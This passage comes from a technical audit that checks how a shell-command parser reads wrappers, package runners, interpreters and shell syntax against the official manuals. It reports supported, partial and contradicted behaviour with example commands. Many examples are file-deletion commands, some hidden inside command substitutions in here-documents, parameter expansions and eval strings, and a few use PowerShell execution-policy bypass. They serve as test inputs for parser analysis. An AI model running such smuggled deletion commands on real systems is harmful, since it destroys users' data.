| W-stdbuf | shellparse.py:449 | -i -o -e take a word | GNU-STDBUF | coreutils.texi, stdbuf invocation | "stdbuf option... command"; "-o mode, --output=mode" | SUPPORTED | joined `-oL` and `--output=L` handled (tested). |
| W-ionice | shellparse.py:450 + :806 | -c -n -p -P -u take a word; -p/-P/-u name a process, no command | IONICE-MAN | ionice.1.adoc, SYNOPSIS + OPTIONS | "ionice [-c class] [-n level] [-t] -p PID" | PARTLY | Short forms right. Long forms `--pid`, `--pgid`, `--uid`, `--class`, `--classdata` take a value too ("*-p*, *--pid* _PID_..."), not listed: `ionice --pid 123` -> reader yields progs=['123']; manual: no command, it sets the priority of process 123. |
| W-caffeinate | shellparse.py:451 | -t -w take a word | CAFFEINATE-MACOS | caffeinate.man.txt, SYNOPSIS | "caffeinate [-disu] [-t timeout] [-w pid] [utility arguments...]" | SUPPORTED | (the page text lists -m too; a flag.) |
| W-unbuffer | shellparse.py:452 | unbuffer runs its operand; no value options | UNBUFFER-MAN | unbuffer-tcl.man | "unbuffer od -c /tmp/fifo \| more"; "use the -p flag" | SUPPORTED | `-p` is a flag. |
| W-chronic | shellparse.py:453 | chronic runs its operand | MOREUTILS | moreutils-home.html, tool list | "chronic: runs a command quietly unless it fails" | SUPPORTED | Options not on that page (chronic man page not opened). |
| W-noglob | shellparse.py:454 | noglob runs its operand | ZSH-GRAMMAR | zsh-grammar.html, Precommand Modifiers | "Filename generation (globbing) is not performed on any of the words." | PARTLY | Running the next command is supported. The words are not globbed, so `noglob rm *.txt` names one literal file; the reader's glob skip would be wrong there (not tested). |
| W-xargs-prog | shellparse.py:456 | xargs runs its operand | POSIX-XARGS | posix-xargs.html, SYNOPSIS + DESCRIPTION | "construct a command line consisting of the utility and argument operands" | SUPPORTED | `xargs sh -c "rm x.txt"` -> deleted x.txt (right). |
| W-xargs-opts | shellparse.py:456 | -E -I -L -n -s -a -d -P --delimiter take a word | POSIX-XARGS, GNU-XARGS | posix-xargs.html OPTIONS; gnu-find.texi "xargs options" | "--max-args=max-args / -n max-args"; "--delimiter delim / -d delim" | PARTLY | Short forms right; `-0`, `-i[str]`, `-l[n]`, `-e[str]` (optional joined) correctly flags. GNU long forms written with `=` in the manual are safe joined. With a space they are not listed: `xargs --max-args 1 cat` -> progs=['1']; `xargs --max-procs 4 cat` -> progs=['4']; `xargs --process-slot-var V cat` -> progs=['V'] (getopt accepts the space form; the manual writes `=`, so this is our gap, not a manual contradiction). |
| W-xargs-a | shellparse.py:798-803 | `-a file` / `--arg-file=file` is a read | GNU-XARGS | gnu-find.texi, --arg-file | "Read names from the file inputfile instead of standard input." | SUPPORTED | |
| W-xargs-I | shellparse.py:456 | after `-I replstr` the rest is read as a plain command | POSIX-XARGS, GNU-XARGS | posix-xargs.html -I | "inserted in arguments in place of each occurrence of replstr" | CONTRADICTED | The replace string is a placeholder for each input line, not a file. `xargs -I NAME rm NAME` -> reader yields deleted=/w/NAME; manual: the files removed are the input lines. Same for `xargs --replace=X rm X` -> deleted=/w/X. (`-I {}` is only saved by the glob skip.) |
| W-xargs-dashdash | shellparse.py:792 | `--` dropped, loop goes on | GNU-XARGS | gnu-find.texi, `--` | "Later arguments, if any, are treated as operands even if they begin with -" | PARTLY | `xargs -- --mycmd` runs `--mycmd`; the reader drops `--mycmd` as a flag. Rare. |

Correction to row W-timeout above: tested afterwards, `timeout --signal KILL 5 cat x.txt` -> reader yields progs=['5'] (read of x.txt lost). The GNU page writes the long form as `--signal=signal`, so this stays a gap of ours, not a manual contradiction; W-timeout stays SUPPORTED for the forms the manuals write.
Extra test for W-noglob: `noglob rm *.txt` -> progs=['rm'], skipped glob (zsh would remove the one file literally named `*.txt`).

#### 2. RUNNERS and RUNNER_SIMPLE (shellparse.py:459-479) with `_strip_wrappers` (shellparse.py:775-787)

General finding (all RUNNERS rows): the pair is matched only when the second word is the sub-command. A tool option before it breaks the match: `uv --directory sub run cat x.txt` -> progs=['uv']; `poetry -C sub run pytest` -> progs=['poetry']; `pnpm --filter a exec cat x.txt` -> progs=['pnpm']. The pnpm page says "pnpm reads its own options up to the command name, before or after the exec keyword"; the poetry page lists `--directory=DIRECTORY (-C)` as a global option. Rows below are about options after the sub-command.

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| R-uv-run | shellparse.py:461 | `uv run [opts] command`; only `--with` takes a word | UV-RUN-DOCS | uv-cli.html (saved; uv-cli.md copy is a 404 page), uv run | "Usage uv run [OPTIONS] [COMMAND]" | PARTLY | Runs a command: supported. Value options are far from complete. Missing (each listed with a value on the page): `--python/-p`, `--directory`, `--project`, `--env-file`, `--with-requirements`, `--with-editable`, `--extra`, `--group`, `--package`, `--index`, `-i`, `-C`, `-f`, `--cache-dir`, `--config-file`. `uv run --python 3.12 pytest` -> progs=['3.12']; `uv run --env-file .env cat x.txt` -> progs=['.env']. `--directory`: "Change to the given directory prior to running the command" (paths also resolve there): `uv run --directory sub pytest` -> progs=['sub']. |
| R-uv-script | shellparse.py:782-784 | `uv run x.py` and `uv run -` run Python | UV-SCRIPTS-DOCS | uv-cli.html, uv run | "uv run file.py is equivalent to uv run python file.py"; "-, the input will be read from stdin" | SUPPORTED | Page also says an HTTP(S) URL is downloaded and run as a script; a URL ending `.py` is caught by the `.py` test, others are not. `--script/-s` (page line "--script, -s") is a flag: `uv run --script tool` -> progs=['tool'], while the page treats `tool` as a script file. |
| R-uv-m | shellparse.py:461 | `-m` is a flag; the module name is read as the program | UV-RUN-DOCS | uv-cli.html, --module | "--module, -m Run a Python module. Equivalent to python -m <module>." | PARTLY | `uv run -m pytest` -> progs=['pytest']; per the page it is `python -m pytest` (module, not a program on PATH). Harmless for files. |
| R-poetry-run | shellparse.py:462 | `poetry run command`, no value options | POETRY-CLI | poetry-cli.md, ## run | "The run command executes the given command inside the project's virtualenv." | PARTLY | Supported for commands. The page adds the word can be a console script from pyproject.toml (a name, not a program on PATH). `poetry run -C sub cat x.txt` -> progs=['sub'] (page lists -C only as a global option; behaviour after `run` not stated). |
| R-pipenv-run | shellparse.py:463 | `pipenv run command`, no value options | PIPENV-CLI | pipenv-commands.md, run | "$ pipenv run [command]"; "Run a custom script defined in Pipfile" | PARTLY | The word may be a Pipfile script name (`pipenv run start`) rather than a program. |
| R-pnpm-exec | shellparse.py:464 | `pnpm exec command`, no value options | PNPM-EXEC | pnpm-exec.html | "Execute a shell command in scope of a project." | PARTLY | MISSING value options `--filter <package_selector>`, `--resume-from <package_name>` (written with a space on the page): `pnpm exec --filter a cat x.txt` -> progs=['a'] (tested). `--shell-mode, -c`: "Runs the command inside a shell": `pnpm exec -c "rm x.txt"` -> reader yields progs=['rm x.txt'], delete lost (npx -c is handled, pnpm -c is not). `-r` runs it in every workspace project (other directories). |
| R-yarn-exec | shellparse.py:465 | `yarn exec command` | YARN-EXEC | yarn-exec.html, Usage + Details | "This command simply executes a shell script within the context of the root directory" | CONTRADICTED | The words are a shell script, run from the workspace root. `yarn exec 'rm x.txt'` -> reader yields progs=['rm x.txt'] (nothing deleted); page example: `yarn exec 'tsc & babel src --out-dir lib'`. Relative paths also resolve from the workspace root, not the current directory. |
| R-bundle-exec | shellparse.py:466 | `bundle exec command` | BUNDLE-EXEC | bundle-exec2.html (bundle-exec.html copy has no usable text) | "This command executes the command, making all gems specified in the Gemfile" | SUPPORTED | `--gemfile=GEMFILE` written with `=` on the page; space form `bundle exec --gemfile G cat x.txt` -> progs=['G'] (our gap only). |
| R-conda-run | shellparse.py:467 | -n -p --cwd take a word | CONDA-RUN | conda-run.html, usage | "conda run [-h] [-n ENVIRONMENT \| -p PATH] [-v] ... [--cwd CWD]" | PARTLY | Short forms right. MISSING long forms `--name`, `--prefix` (page: "-n, --name", "-p, --prefix"): `conda run --name env1 cat x.txt` -> progs=['env1']; `conda run --prefix /p cat x.txt` -> executed=['/p'], progs=['p']. `--cwd`: "Current working directory for command to run in": `conda run --cwd /tmp cat x.txt` -> reads /w/x.txt (should resolve under /tmp). |
| R-pixi-run | shellparse.py:468 | `pixi run task`, no value options | PIXI-RUN | pixi-run.html, Usage + Options | "pixi run [OPTIONS] [TASK]..."; "--environment (-e) <ENVIRONMENT>" | CONTRADICTED | Empty set is wrong: `-e`, `-p`, `--config-file`, `--auth-file` and more take a value: `pixi run -e dev cat x.txt` -> progs=['dev']. `--dry-run (-n)`: "only print the command that would run": `pixi run -n rm x.txt` -> reader yields deleted=x.txt. TASK may be a pixi task name, not a program. |
| R-hatch-run | shellparse.py:469 + :785 | `hatch run`; a first word with `:` -> nothing read | HATCH-CLI | hatch-cli.html, hatch run | "the preceding component will be interpreted as the name of the environment to target" | CONTRADICTED | Only the part before the colon is the environment; the rest is the command (page: `hatch run +py=3.10 -version=9000 test:pytest` "would execute pytest"). `hatch run test:rm x.txt` -> reader yields nothing; manual: rm x.txt runs in env `test`. Leading `+name=value` matrix words are not skipped: `hatch run +py=3.11 cat x.txt` -> progs=['+py=3.11']. `hatch run` has only `--help` (`-e` is a root option), so the empty set is right. |
| R-rye-run | shellparse.py:470 | `rye run command`, no value options | RYE-RUN | rye-run.html, Arguments/Options | "--pyproject : Use this pyproject.toml file"; "-l, --list : List all commands" | PARTLY | `--pyproject` takes a file: `rye run --pyproject p cat x.txt` -> progs=['p']. `-l` lists only (reader: nothing, right). Word may be a Rye script name. |
| R-bun-x | shellparse.py:471 | `bun x pkg`; no value options | BUNX-DOCS | bunx.html | "bunx is an alias for bun x"; "--package <pkg> or -p <pkg>" | PARTLY | Running a package binary: supported. MISSING `-p/--package` value: see R-bunx. |
| R-npx | shellparse.py:475 + :779-781 | --package, -c, --call take a word; -c/--call string run by sh | NPX-MAN | npx.md, Description + Compatibility | "If no -c or --call option is provided, then the positional arguments are used to generate the command string"; "-p ... shorthand for --package in npx" | PARTLY | `-c`/`--call` shell reading: supported (`npx -c "rm x.txt"` -> deleted x.txt). MISSING `-p`: `npx -p pkg cmd` -> reader yields progs=['pkg']. The first word is a package spec, e.g. `npx foo@latest bar` -> progs=['foo@latest'] (the binary is taken from the package's bin field, per the page). The fetch from the registry is not drawn. |
| R-bunx | shellparse.py:476 | bunx, no value options | BUNX-DOCS | bunx.html, Package flag + Flags | "-p, --package string Specify package to install" | CONTRADICTED | `bunx -p renovate renovate-config-validator` -> reader yields progs=['renovate']; manual: the program run is renovate-config-validator. `--bun` is a flag (right). |
| R-pnpx | shellparse.py:477 | pnpx, no value options | PNPM-DLX | pnpm-dlx.html, pnpx + Options | "--package <name> The package to install before running the command."; "--shell-mode, -c Runs the command inside of a shell" | PARTLY | Page writes `--package =pkg` (joined), so the empty set is mostly safe; space form `pnpx --package pkg cmd` -> progs=['pkg']. `pnpx -c "rm x.txt"` -> progs=['rm x.txt'], delete lost. `pnpm dlx` (same command) is not in RUNNERS: `pnpm dlx cowsay` -> progs=['pnpm']. |

#### 3. INTERPRETERS (shellparse.py:504-547), `_interp_key` (shellparse.py:551-557), interpreter branch of `_interpret` (shellparse.py:1871-1920)

How options are split: `VALUE_OPTS[name] = inline | module | value | script_opts` (shellparse.py:694-695), so an option not in one of the four sets is a plain flag and the next word becomes the first operand (read as the script).

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| I-key | shellparse.py:551-557 | `python3.12` is python; `pypy3` is pypy | PYTHON-CMDLINE | python-cmdline.html | (no sentence about versioned names found) | PARTLY | The page shows `python`, not `python3.12`; versioned names are our own (reasonable) reading. `pypy3` is not on pypy.1.rst either. `python3.12 x.py` -> executed x.py. |
| I-python | shellparse.py:519 | -c inline; -m module; -W -X --check-hash-based-pycs take a word; stdin | PYTHON-CMDLINE | python-cmdline.html, 1.1 Command line + options | "python [-bBdEhiIOPqRsSuvVWx?] [-c command \| -m module-name \| script \| - ] [args]" | SUPPORTED | -c "Execute the Python code in command"; -m "Locate the module ... execute its contents"; "-W arg"; "-X" with values; "--check-hash-based-pycs default\|always\|never"; `-` "Read commands from standard input". Joined `-Wignore`, `-Xdev` handled. `-x` "Skip the first line of the source" is a flag (right). |
| I-python-script | shellparse.py:1908-1913 | the first operand is a script only if it looks like a path | PYTHON-CMDLINE | python-cmdline.html, synopsis | "python myscript.py" ("script" operand) | PARTLY | Manual: the first operand after options is always the script file. The path-look test is our own: `python3 tool` -> skipped subcommand_not_script (tool is a file run). |
| I-pypy | shellparse.py:520 | -c inline, -m module; no value options; no stdin | PYPY-MAN | pypy.1.rst, SYNOPSIS + OPTIONS | "[-c cmd \| -m mod \| file.py \| - ]"; "-W ARG"; "--jit ARG" | PARTLY | MISSING value options `-W ARG`, `--jit ARG` (and `-X` values): `pypy -W ignore x.py` -> reader skips, x.py not drawn. `-` (stdin) is in the synopsis but stdin=False: `pypy - <<< "..."` text not read. |
| I-node | shellparse.py:522 | -e --eval -p --print inline; -r --require take a word; stdin | NODE-CLI | node-cli.md, Synopsis + options | "node [options] [V8 options] [<program-entry-point> \| -e \"script\" \| -] [--] [arguments]" | PARTLY | Inline and stdin supported. `-r`: "Preload the specified module at startup ... may be either a path to a file" -> the module runs but is not drawn as executed (`node -r ./hook.js app.js` -> only app.js). MISSING `-C condition` (written with a space): `node -C dev app.js` -> app.js not drawn. `--import=module`, `--env-file=file` are written with `=` on the page; space forms misread: `node --import ./hook.mjs app.js` -> hook.mjs executed, app.js lost; `node --env-file .env app.js` -> executed=['.env']. `--run`: "runs a specified command from a package.json's scripts" (skipped; fine). |
| I-node-check | shellparse.py:521 comment "-c only checks" | `-c` / `--check` only check; the code treats them as flags | NODE-CLI | node-cli.md, `-c`, `--check` | "Syntax check the script without executing." | CONTRADICTED | `node -c app.js` -> reader yields executed=['app.js']; manual: app.js is not run. Same for `node --check app.js`. |
| I-tsx | shellparse.py:524 | tsx used like node: same inline and -r; no stdin | TSX-DOCS | tsx-node-enhancement.md; tsx-watch-mode.md | "tsx is a drop-in replacement for node ... supports all command-line flags" | PARTLY | Same gaps as I-node; stdin=False although node has `-`. `tsx watch ./file.ts` ("tsx watch ./file.ts" on the watch page) -> reader skips subcommand_not_script; manual: file.ts runs (re-run on change). |
| I-ts-node | shellparse.py:525 | only `-e` inline | TS-NODE-README | tsnode-readme.md, CLI | "supports --print (-p), --eval (-e), --require (-r) and --interactive (-i)"; "ts-node -P <path/to/tsconfig>" | CONTRADICTED | MISSING `--eval`, `-p/--print` (inline), `-r/--require`, `-P/--project` (value). `ts-node --project tsconfig.json app.ts` -> reader yields executed=['tsconfig.json'], app.ts lost; `ts-node -r ./h.js app.ts` -> executed=['./h.js'], app.ts lost. |
| I-bun | shellparse.py:527 | -e --eval -p --print inline; `run` -> script, `test` -> none | BUN-RUN-DOCS | bun-run.html, Usage + flags | "bun [bun flags] run <script> [script flags]"; "--eval string Evaluate argument as a script." | PARTLY | Inline and `run` supported. MISSING value options `--preload/-r/--require/--import string`, `--cwd string`, `--config/-c`, `--filter string`: `bun --preload ./h.ts app.ts` -> executed=['./h.ts'], app.ts lost; `bun --cwd sub app.ts` -> skipped. Stdin: "bun run - reads JavaScript ... from stdin" but stdin=False: `bun run - <<< "..."` not read. `bun run dev` may be a package.json script (skip is right). |
| I-deno | shellparse.py:529 | `run` script, `eval` inline, `test` none; stdin; no sub -> skip | DENO-RUN-DOCS, DENO-EVAL-DOCS | deno-run.html, Usage + stdin + options | "The run subcommand is optional — you can also just use deno <file>" | CONTRADICTED | Code line 1903 skips when no sub-command: `deno app.ts` -> reader yields skipped subcommand_not_script; manual: app.ts runs. Also MISSING value options `--config, -c`, `--import-map`: `deno run --config deno.json app.ts` -> executed=['deno.json'], app.ts lost. Stdin `deno run -` ("echo ... \| deno run -") supported. deno-eval.html copy has no usable text (eval row not confirmed). |
| I-sh | shellparse.py:530 | `-c` inline (next word); stdin; shell | POSIX-SH | posix-sh.html, SYNOPSIS + OPTIONS -c | "sh -c [-abCefhimnuvx] [-o option]... command_string [command_name [argument...]]" | CONTRADICTED | The command string is the first OPERAND after all options, not the word after `-c`. `sh -c -e 'rm x.txt'` -> reader yields progs=['-e']; `sh -ce 'rm x.txt'` -> progs=['e','sh']; manual: rm x.txt runs. MISSING `-o option` / `+o option`: `sh -o errexit run.sh` -> skipped, run.sh lost. `-n`: chap02 set -n "shall read commands but does not execute them": `sh -n run.sh` -> executed=['run.sh']. `-s`: "sh -s ... [argument ...]" reads stdin: `sh -s arg1 <<'EOF' ... EOF` -> here-document not read (skipped as script name). |
| I-bash | shellparse.py:531 | `-c` inline; stdin; shell | BASH-INVOCATION | bash.1, OPTIONS | "commands are read from the first non-option argument command_string" | CONTRADICTED | Same as I-sh: `bash -c -e 'rm x.txt'` misread. MISSING `-O shopt_option` / `+O` and `-o`: `bash -O extglob run.sh` -> skipped, run.sh lost. `--rcfile file` / `--init-file file` take a word: `bash --rcfile r.sh run.sh` -> executed=['r.sh'], run.sh lost (and rcfile is read only when interactive). `-D`: "This implies the -n option; no commands will be executed": `bash -D run.sh` -> executed. `-s` like I-sh. |
| I-zsh | shellparse.py:532 | `-c` inline; stdin; shell | ZSH-INVOCATION | zsh-invocation.html, 4.1 | "-c Take the first argument as a command to execute" | PARTLY | `-c` supported. MISSING `-o name` / `+o name` (page: "-o acts like a single-letter option, but takes a following string") and `--emulate mode` ("followed (in a separate word) by an emulation mode"): `zsh -x -o shwordsplit scr.sh` (the page's own example) -> skipped, scr.sh lost; `zsh --emulate sh run.sh` -> skipped. |
| I-dash | shellparse.py:533 | `-c` inline; stdin; shell | DASH-MAN | dash.1, SYNOPSIS + -c | "-c Read commands from the command_string operand" | PARTLY | Same operand rule as POSIX. MISSING `-o option_name` (synopsis "[-o option_name]"): `dash -o errexit run.sh` -> skipped, run.sh lost. |
| I-fish | shellparse.py:534 | -c --command inline; -C --init-command take a word; not read as shell; no stdin | FISH-MAN | fish.html, Synopsis + options | "-c or --command=COMMAND Evaluate the specified commands"; "-C or --init-command=COMMANDS Evaluate specified commands" | PARTLY | `-c` is program text: supported (fish text is not read as sh, so `fish -c 'rm x.txt'` draws nothing; our choice, fish syntax differs). `-C` is also program text but sits in `value`, so it is not even URL-scanned. MISSING value options `-o/--debug-output DEBUG_FILE`, `-p/--profile PROFILE_FILE`, `-d`, `-f`: `fish -o dbg.txt run.fish` -> executed=['dbg.txt'] (dbg.txt is written, run.fish runs). `-n or --no-execute`: "Do not execute any commands, only perform syntax checking": `fish -n run.fish` -> executed=['run.fish']. |
| I-ruby | shellparse.py:536 | -e inline; -C -E -I -r take a word; stdin | RUBY-MAN | ruby.1, SYNOPSIS + OPTIONS | "[-C directory] [-E external[:internal]] [-I directory] ... [-e command] ... [-r library]" | PARTLY | Listed options right. MISSING `-X directory` (same as -C per OPTIONS "-C directory / -X directory"). `-c`: "check the syntax of the script and exit without executing": `ruby -c x.rb` -> reader yields executed=['x.rb'] (CONTRADICTED part). `-n`/`-p`: "iterate over file name arguments" and `-i` in-place edit: `ruby -i.bak -pe "x" a.txt` -> a.txt not drawn (perl has this handling, ruby does not). `-S`: script searched on PATH: `ruby -S rake` -> skipped (rake is a script run). `-C dir` changes directory before the script; path not re-based. |
| I-php | shellparse.py:539-541 | -r -B -R -E inline; -c -d -S -t take a word; -f -F script; stdin | PHP-CLI-OPTIONS | php-options.html, options list | "-l --syntax-check Syntax check but do not execute the given PHP code." | PARTLY | Listed options match the page ("-r --run", "-B/-R/-E", "-F --process-file PHP file to execute", "-c --php-ini", "-d --define", "-S --server", "-t --docroot"). Not handled: `-l` (lint), `-s` (syntax-highlight, "Display colour syntax highlighted source"), `-w` ("Display source with comments ... stripped") run nothing: `php -l x.php` -> reader yields executed=['x.php']. `--rf/--rc/--re <name>` take a word (no file effect). |
| I-lua | shellparse.py:542 | -e inline; -l takes a word; stdin | LUA-MAN | lua-manual.html (5.4 lua.html) + lua.1.html | "After handling its options, lua runs the given script." | CONTRADICTED | Code returns after inline text, so a script after `-e` is dropped. `lua -e "x=1" x.lua` -> reader yields progs=['lua'] only; manual: x.lua is run after the -e statement. Options list (-e, -l, -i, -v, -E, -W, `--`, `-`) otherwise right. |
| I-julia | shellparse.py:544-545 | -e --eval -E --print inline; -m --module; -L -p -t -J take a word | JULIA-CLI | julia-cli.html, switches table | "-e, --eval <expr> Evaluate <expr>"; "-L, --load <file> Load <file> immediately on all processors" | PARTLY | Listed options right. `-L file` runs the file but is a `value`, not drawn as executed. MISSING value options `-C, --cpu-target <target>`, `-H, --home <dir>`, `--machine-file <file>` (hosts file): `julia -C native x.jl` -> skipped, x.jl lost. |
| I-Rscript | shellparse.py:546 | -e inline; no stdin | RSCRIPT-MAN | rscript-rproject.html, Usage + Arguments | "Rscript [options] file [args]"; "'-' indicates 'stdin'" | PARTLY | -e supported; options are all `--name` (joined), so no value list needed. stdin=False although `-` means stdin. |
| I-osascript | shellparse.py:547 | -e inline; -l -s take a word; no stdin | OSASCRIPT-MACOS | osascript.man.txt, SYNOPSIS + DESCRIPTION | "osascript [-l language] [-i] [-s flags] [-e statement \| programfile]" | PARTLY | Listed options right. stdin=False although the page lists "Passed in using standard input" and `-` as the script name. |
| I-pwsh | shellparse.py:549 | -Command -c inline; -File -f script | PWSH-MAN | pwsh.md, Syntax + Parameters | "All parameters are case-insensitive."; "-Command \| -c"; "-File \| -f" | CONTRADICTED | Case: `pwsh -file script.ps1` -> reader yields executed=['/w/ile', 'script.ps1'] (split as `-f` + `ile`); `pwsh -command "x"` -> not read as inline. MISSING value options `-ExecutionPolicy/-ex/-ep`, `-WorkingDirectory/-wd`, `-ConfigurationFile`, `-SettingsFile`, `-InputFormat`, `-OutputFormat`, `-WindowStyle`, and program-text options `-CommandWithArgs/-cwa`, `-EncodedCommand/-e/-ec` (Base64 command): `pwsh -ep Bypass script.ps1` -> skipped, script.ps1 lost. -File `-` and -Command `-` read stdin; stdin=False. |

##### Interpreter branch of `_interpret` (shellparse.py:1871-1920)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| IB-inline-shell | shellparse.py:1885-1889 | shell inline text is read again as shell | POSIX-SH, BASH-INVOCATION | posix-sh.html -c | "Read commands from the command_string operand." | SUPPORTED | (subject to the operand-position bug in I-sh). |
| IB-inline-other | shellparse.py:1890-1894 | other inline text: only whole URL strings (and python open-writes) drawn | none cited at this line | not applicable (our evidence rule) | — | NOT IN MANUAL | No manual states which hosts a program text contacts; this is our own evidence rule. Marked as none cited. |
| IB-inline-return | shellparse.py:1895 | after inline text, operands are never a script | PYTHON-CMDLINE, RUBY-MAN, NODE-CLI | python-cmdline.html; ruby.1 -e | ruby: "telling Ruby not to search the rest of the arguments for a script file name" | PARTLY | True for python, ruby, node, osascript ("will not look for a filename"). Wrong for lua (I-lua). |
| IB-module | shellparse.py:1896-1897 | with a module option or a `none` sub-command, nothing more drawn | PYTHON-CMDLINE | python-cmdline.html -m | "Locate the module ... and execute its contents as the __main__ module." | SUPPORTED | |
| IB-stdin | shellparse.py:1898-1905 | with stdin=True, no operand or `-`, here-doc / here-string text is the program | POSIX-SH, PYTHON-CMDLINE | posix-sh.html DESCRIPTION; python-cmdline.html `-` | sh: "execute commands read from a command line string, the standard input, or a specified file" | PARTLY | Supported where stdin=True. With `sh -s arg1 <<EOF` the first operand is an argument, not a script, so the here-doc is skipped (I-sh). Interpreters whose pages list stdin but have stdin=False: pypy, tsx, bun (`bun run -`), Rscript, osascript, pwsh. |
| IB-deno-skip | shellparse.py:1906-1908 | deno with no sub-command is skipped | DENO-RUN-DOCS | deno-run.html | "The run subcommand is optional — you can also just use deno <file>" | CONTRADICTED | `deno app.ts` -> skipped; app.ts runs (see I-deno). |
| IB-script | shellparse.py:1911-1919 | first operand is executed only if it looks like a path; `-` -> nothing | per-interpreter pages | python-cmdline.html, bash.1 ARGUMENTS | bash.1 "the first argument is assumed to be the name of a file containing shell commands" | PARTLY | The path-look test is our own (to skip `bun install`-style sub-commands). For python/bash/sh/ruby/lua the manual makes the first operand a file regardless of its look: `bash tool` -> skipped. |
| IB-script-opts | shellparse.py:1876-1878 | `-f`/`-File` style values are executed | PHP-CLI-OPTIONS, PWSH-MAN | php-options.html -f; pwsh.md -File | php: "-f --file Parse and execute the specified file." | SUPPORTED | |

#### 4. shellread.py readings (docstring lines 1-45) and `eval` (shellparse.py:1722-1731)

Sources: posix-V3_chap02.html and posix-xbd-chap03.html (mapper-rules-sources copies), bash.1 (manuals/B/pages copy). Word values below come from `read_commands(...)` directly.

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| S-dq-backslash | shellread.py:24-25, 79-99 | in double quotes a backslash is kept unless before `$`, backquote, `"`, backslash, newline | POSIX-SH-2.2.3 | chap02 2.2.3 Double-Quotes | "the <backslash> shall retain its special meaning ... only when immediately followed by" | PARTLY | Text is right: `cat "a\b.txt"` -> word `a\b.txt`; `cat "a\$b.txt"` -> word `a$b.txt`. But that word is still marked dynamic (shellread.py:283 tests the raw text for `$`), so the reader skips it: `cat "a\$b.txt"` -> skipped dynamic, while the shell reads the literal file `a$b.txt`. |
| S-heredoc | shellread.py:26-27, 330-357 | unquoted here-document body: `$( .. )` and backquote substitutions are commands | POSIX-SH-2.7.4 (+ POSIX-SH-2.6.3 in code) | chap02 2.7.4; 2.6.3 | 2.7.4 "expanded ... for parameter expansion, command substitution, and arithmetic expansion"; 2.6.3 "$( commands ) or (backquoted version): ` commands `" | PARTLY | `$( )` form works: `cat <<EOF` / `$(rm x.txt)` / `EOF` -> deleted x.txt; quoted delimiter -> nothing (right). Backquote form does NOT work: `cat <<EOF` / `` `rm y.txt` `` / `EOF` -> reader yields progs=['cat'] only; the same line with `$(rm z.txt)` draws only z.txt. The docstring's own claim for backquotes is not met. |
| S-param-word | shellread.py:28-29 | the word of `${NAME:-word}` and the other forms is expanded | POSIX-SH-2.6.2 | chap02 2.6.2 | "${parameter:-[word]} Use Default Values ... the expansion of word"; "${parameter#[word]} ... The word shall be expanded to produce a pattern." | PARTLY | `:-`, `:=`, `:+`, `:?` forms work. The four pattern forms (`#`, `##`, `%`, `%%`), whose word the page also says "shall be expanded", do not: `echo ${X#$(rm x.txt)}` -> reader yields progs=['echo'] only; `${X%%$(rm x.txt)}` same. |
| S-arith-for | shellread.py:30-31 | `for (( .. ))` expressions get double-quote expansions: a substitution in the header is a command | BASH-COMPOUND-ARITH | bash.1, Compound Commands `((expression))` and `for (( expr1 ; expr2 ; expr3 ))`; ARITHMETIC EVALUATION | "The expression undergoes the same expansions as if it were within double quotes" | PARTLY | The quoted sentence is under `((expression))` (and `$((...))`), not under the arithmetic `for`; the `for` entry says only "evaluate the arithmetic expression expr1" and ARITHMETIC EVALUATION says "parameter expansion is performed before the expression is evaluated". Applying it to `for ((` is a reasonable inference, not a sentence. Reader: `for ((i=$(rm x.txt); i<3; i++))` -> deleted x.txt; body read. |
| S-coproc | shellread.py:32, 240-244, 364-368 | `coproc [NAME] command`: coproc is a reserved word before a command | BASH-COPROC | bash.1, Coprocesses | "A coprocess is a shell command preceded by the coproc reserved word." | SUPPORTED | `coproc rm x.txt` -> deleted x.txt; `coproc NAME { cat x.txt; }` -> reads x.txt. |
| S-herestring | shellread.py:33 | a here-string is the command's standard input | BASH-HERE-STRING | bash.1, Here Strings | "supplied as a single string, with a newline appended, to the command on its standard input" | SUPPORTED | `cat <<< "hi"` -> stdin_text 'hi'; `bash <<< "rm x.txt"` reads hosts only (design choice in IB-stdin). |
| S-name | shellread.py:37-38 | an assignment word is a name then `=`/`+=`; a name does not start with a digit | POSIX-XBD-3.216 | posix-xbd-chap03.html, 3.216 Name | "The first character of a name is not a digit." | CONTRADICTED | `1A=1 cat x.txt` -> read_commands gives assigns=[('1A','1')] and the command `cat x.txt`. By 3.216, `1A=1` is not an assignment, so it is the command name and `cat`, `x.txt` are its arguments (no file read by cat). Reader yields reads=x.txt, progs=['cat']. (`A-B=1 cat x.txt` is handled right: progs=['A-B=1'].) |
| S-append | shellread.py:39 | `+=` appends | BASH-PARAMETERS-APPEND | bash.1, PARAMETERS | "value is expanded and appended to the variable's value" | SUPPORTED | `X+=y cat x.txt` -> reads x.txt. |
| S-translate | shellread.py:40-41 | `$"..."` read as a double-quoted string | BASH-TRANSLATING-STRINGS | bash.1, Translating Strings | "the dollar sign is ignored, and the string is treated as double-quoted" | CONTRADICTED | Reading not done: `cat $"x.txt"` -> read_commands gives word text `$x.txt`, dynamic=True; reader yields skipped dynamic. Per bash.1 (untranslated) the file read is x.txt. |
| S-eval | shellparse.py:1722-1731 | eval joins its arguments with single spaces and runs them in this shell | POSIX-SH-EVAL | chap02 2.15 eval | "construct a command string by concatenating arguments together, separating each with a <space>" | SUPPORTED | `eval "rm x.txt"`, `eval rm x.txt`, `eval 'cat a.txt; rm b.txt'` all drawn; `eval "rm $F"` -> skipped dynamic (unknown value, right). Note: words are joined from their quote-removed text, so `eval "rm 'my file'"` style re-quoting is kept, but `eval rm \"a b\"` (escaped quotes) would be joined after quote removal; not tested. |

#### Counts

Rows checked: 94 (counted from the tables; the "correction / extra test" note after section 1 is not a row).

- SUPPORTED: 31
- PARTLY: 42
- NOT IN MANUAL: 1 (IB-inline-other, which is also "none cited")
- CONTRADICTED: 20

Rows with no [src] cited: IB-inline-other (shellparse.py:1890-1894). Every WRAPPERS / RUNNERS / INTERPRETERS entry has a [src].

#### CONTRADICTED rows (made-up example -> what the reader yields; what the manual says)

1. W-sudo-e: `sudo -e notes.txt` -> progs=['notes.txt']; sudo edits the file and runs no program.
2. W-sudo-l: `sudo -l rm x.txt` -> deleted=x.txt; sudo only lists whether rm is allowed.
